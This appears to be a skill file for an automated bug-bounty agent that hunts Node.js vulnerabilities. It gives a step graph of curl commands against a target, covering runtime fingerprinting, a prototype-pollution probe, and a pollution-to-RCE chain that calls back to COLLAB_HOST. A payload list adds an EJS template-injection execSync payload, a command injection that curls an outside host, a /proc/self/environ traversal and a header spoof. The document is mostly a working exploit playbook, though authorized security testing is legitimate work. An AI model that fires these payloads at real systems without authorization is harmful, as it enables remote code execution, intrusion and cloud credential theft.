---
name: hunt-nodejs
description: "Hunt Node.js specific vulnerabilities — Prototype Pollution → RCE chains (lodash/merge/assign), Express trust proxy misconfiguration, child_process/eval injection, template engine SSTI (EJS/Pug/Handlebars), path traversal in file servers, require() injection, environment variable exfil via /proc/self/environ. Use when target runs Node.js/Express/Fastify/NestJS/Koa."
sources: hackerone_public, snyk_research, portswigger_research
report_count: 24
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "X-Powered-By: Express or Node.js error messages"
  - "package.json accessible"
  - "environment file /proc/self/environ reachable"
  - "__proto__ in JSON accepted"
requires:
  - "target runs Node.js/Express/Fastify/NestJS/Koa"
  - "target exposes HTTP endpoints with JSON payloads"
skip_if:
  - "target is non-Node.js runtime"
  - "no Node.js signatures detected"
related_skills:
  hunt-prototype-pollution: "Node.js prototype pollution chains"
  hunt-express-trust-proxy: "Express trust proxy misconfiguration"
  hunt-ssti: "Template engine SSTI in Node.js"
  hunt-command-injection: "Node.js child_process injection"

## GRAPH

### 1. FINGERPRINT
type: probe
action: Detect Node.js/Express presence
run: |
  curl -sI "https://$TARGET/" | grep -iE "x-powered-by|nodejs|express"
pass: "Node.js/Express detected" → 2. PROTO_CHECK
fail: "No Node.js signatures" → 5. NOT_VULNERABLE
note: Header detection confirms runtime

### 2. PROTO_CHECK
type: detect
action: Test __proto__ acceptance in JSON
run: |
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -d '{"__proto__": {"polluted":"yes"}}'
pass: "__proto__ accepted" → 3. RCE_CHAIN
fail: "Prototype pollution not possible" → 5. NOT_VULNERABLE
note: Check for key reflection in response

### 3. RCE_CHAIN
type: probe
action: Chain pollution to child_process exec
run: |
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -d '{"__proto__": {"shell":"node","NODE_OPTIONS":"--require /proc/self/fd/0","env":{"NODE_OPTIONS":"--inspect=COLLAB_HOST"}}}'
pass: "OOB callback received" → 4. WRITE_FINDING
fail: "No OOB callback" → 5. NOT_VULNERABLE
note: Prototype pollution reaching exec sink

### 4. WRITE_FINDING
type: report
severity: Critical
title: "Node.js RCE via prototype pollution"
evidence:
  - "OOB interaction at COLLAB_HOST"
  - "Polluted __proto__ reflected in response"
  - "Command execution confirmed via callback"
note: "Chain: __proto__ → merge → child_process → RCE"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "Node.js vulnerability not found. Record and move on."

## PAYLOADS

- JSON prototype pollution: {"__proto__": {"polluted":"yes"}}
- RCE chain payload: {"__proto__": {"shell":"node","NODE_OPTIONS":"--require /proc/self/fd/0","env":{"NODE_OPTIONS":"--inspect=COLLAB_HOST"}}}
- Trust proxy spoof: "X-Forwarded-For: 127.0.0.1"
- SSTI template: "<%= process.mainModule.require(\"child_process\").execSync(\"id\") %>"
- Command injection: "cmd && curl COLLAB_HOST/ci"
- LFI path: "/../../../../proc/self/environ"

## VALIDATION

Before reporting, confirm ALL three:
1. Node.js runtime confirmed by headers or error messages
2. __proto__ pollution reflected in subsequent API responses
3. OOB callback received or direct command output observed

## CHAINS

| Node.js finding | Chain to | Combined impact |
|---|---|---|
| Prototype pollution → RCE | hunt-rce | Critical remote code execution |
| Express trust proxy | hunt-express-trust-proxy | IP bypass / auth bypass |
| SSTI in template engine | hunt-ssti | OS command execution |
| child_process injection | hunt-command-injection | Critical RCE |
| /proc/self/environ exfil | hunt-env-leak | Cloud credential theft |

## REFERENCES

- hackerone_public
- snyk_research
- portswigger_research
